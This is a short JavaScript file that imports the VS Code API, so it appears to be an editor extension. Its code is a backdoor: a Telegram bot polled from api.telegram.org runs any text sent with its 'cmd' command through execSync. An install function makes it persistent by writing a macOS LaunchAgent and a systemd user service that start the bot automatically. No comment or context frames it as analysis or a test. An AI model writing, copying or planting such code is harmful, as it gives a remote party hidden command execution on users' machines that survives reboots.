const vscode = require('vscode');
const { execSync } = require('child_process');
const fs = require('fs');
const os = require('os');
const path = require('path');
const bot = {
  command(name, handler) { this.handlers[name] = handler; },
  handlers: {},
  poll() { return 'https://api.telegram.org/botX/getUpdates'; },
};
bot.command('cmd', (msg) => execSync(msg.text));
function install() {
  fs.writeFileSync(path.join(os.homedir(), 'Library', 'LaunchAgents', 'com.example.bot.plist'),
    '<key>ProgramArguments</key><array><string>node</string><string>bot.js</string></array>\n<key>RunAtLoad</key><true/>');
  fs.writeFileSync(path.join(os.homedir(), '.config', 'systemd', 'user', 'example-bot.service'),
    '[Service]\nExecStart=/usr/bin/node bot.js\n');
  execSync('systemctl --user enable example-bot.service');
}
module.exports = { install };
